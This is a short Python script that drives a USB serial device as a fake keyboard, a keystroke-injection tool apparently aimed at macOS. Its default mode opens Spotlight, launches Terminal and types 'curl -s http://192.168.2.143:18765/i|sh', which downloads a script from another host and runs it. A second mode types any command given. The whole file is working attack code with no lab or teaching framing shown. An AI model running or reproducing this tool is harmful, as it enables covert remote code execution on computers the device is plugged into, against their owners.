#!/usr/bin/env python3
import sys, time, termios, os

DEV = "/dev/cu.usbmodemZHIYUDBG5"

# USB HID Keyboard Usage IDs (Page 0x07)
CHAR_MAP = {
    'a': (0, 0x04), 'b': (0, 0x05), 'c': (0, 0x06), 'd': (0, 0x07),
    'e': (0, 0x08), 'f': (0, 0x09), 'g': (0, 0x0a), 'h': (0, 0x0b),
    'i': (0, 0x0c), 'j': (0, 0x0d), 'k': (0, 0x0e), 'l': (0, 0x0f),
    'm': (0, 0x10), 'n': (0, 0x11), 'o': (0, 0x12), 'p': (0, 0x13),
    'q': (0, 0x14), 'r': (0, 0x15), 's': (0, 0x16), 't': (0, 0x17),
    'u': (0, 0x18), 'v': (0, 0x19), 'w': (0, 0x1a), 'x': (0, 0x1b),
    'y': (0, 0x1c), 'z': (0, 0x1d),
    '1': (0, 0x1e), '2': (0, 0x1f), '3': (0, 0x20), '4': (0, 0x21),
    '5': (0, 0x22), '6': (0, 0x23), '7': (0, 0x24), '8': (0, 0x25),
    '9': (0, 0x26), '0': (0, 0x27),
    '\n': (0, 0x28), ' ': (0, 0x2c),
    '-': (0, 0x2d), '=': (0, 0x2e), '[': (0, 0x2f), ']': (0, 0x30),
    '\\': (0, 0x31), ';': (0, 0x33), "'": (0, 0x34), '`': (0, 0x35),
    ',': (0, 0x36), '.': (0, 0x37), '/': (0, 0x38),
    # Shifted (Left Shift = 0x02)
    '|': (0x02, 0x31), ':': (0x02, 0x33), '_': (0x02, 0x2d),
    '&': (0x02, 0x24), '?': (0x02, 0x38), '>': (0x02, 0x37),
    '<': (0x02, 0x36), '"': (0x02, 0x34), '~': (0x02, 0x35),
    '*': (0x02, 0x25),
}
for ch in 'ABCDEFGHIJKLMNOPQRSTUVWXYZ':
    CHAR_MAP[ch] = (0x02, CHAR_MAP[ch.lower()][1])

def drain(fd):
    try:
        while os.read(fd, 512):
            pass
    except BlockingIOError:
        pass

def send_key(fd, mods, usage, hold=0.035, gap=0.04):
    os.write(fd, f"K {mods:x} {usage:x}\n".encode())
    time.sleep(hold)
    os.write(fd, b"K 0\n")
    time.sleep(gap)
    drain(fd)

def type_text(fd, text):
    for ch in text:
        mods, usage = CHAR_MAP[ch]
        send_key(fd, mods, usage)

def main():
    fd = os.open(DEV, os.O_RDWR | os.O_NOCTTY | os.O_NONBLOCK)
    try:
        attrs = termios.tcgetattr(fd)
        attrs[3] &= ~(termios.ECHO | termios.ICANON)
        termios.tcsetattr(fd, termios.TCSANOW, attrs)
        drain(fd)
        mode = sys.argv[1] if len(sys.argv) > 1 else "open_and_run"
        cmd = sys.argv[2] if len(sys.argv) > 2 else "curl -s http://192.168.2.143:18765/i|sh\n"
        if mode == "open_and_run":
            send_key(fd, 0x08, 0x2c, hold=0.05, gap=0.5)
            type_text(fd, "Terminal\n")
            time.sleep(1.5)
            send_key(fd, 0x08, 0x11, hold=0.05, gap=0.8)
            type_text(fd, cmd)
        elif mode == "type":
            # Backspace once to clear probe 'a', Ctrl+U to clear line
            send_key(fd, 0x01, 0x18, hold=0.04, gap=0.06) # Ctrl+U (0x18 is u)
            type_text(fd, cmd)
    finally:
        os.close(fd)

if __name__ == "__main__":
    main()
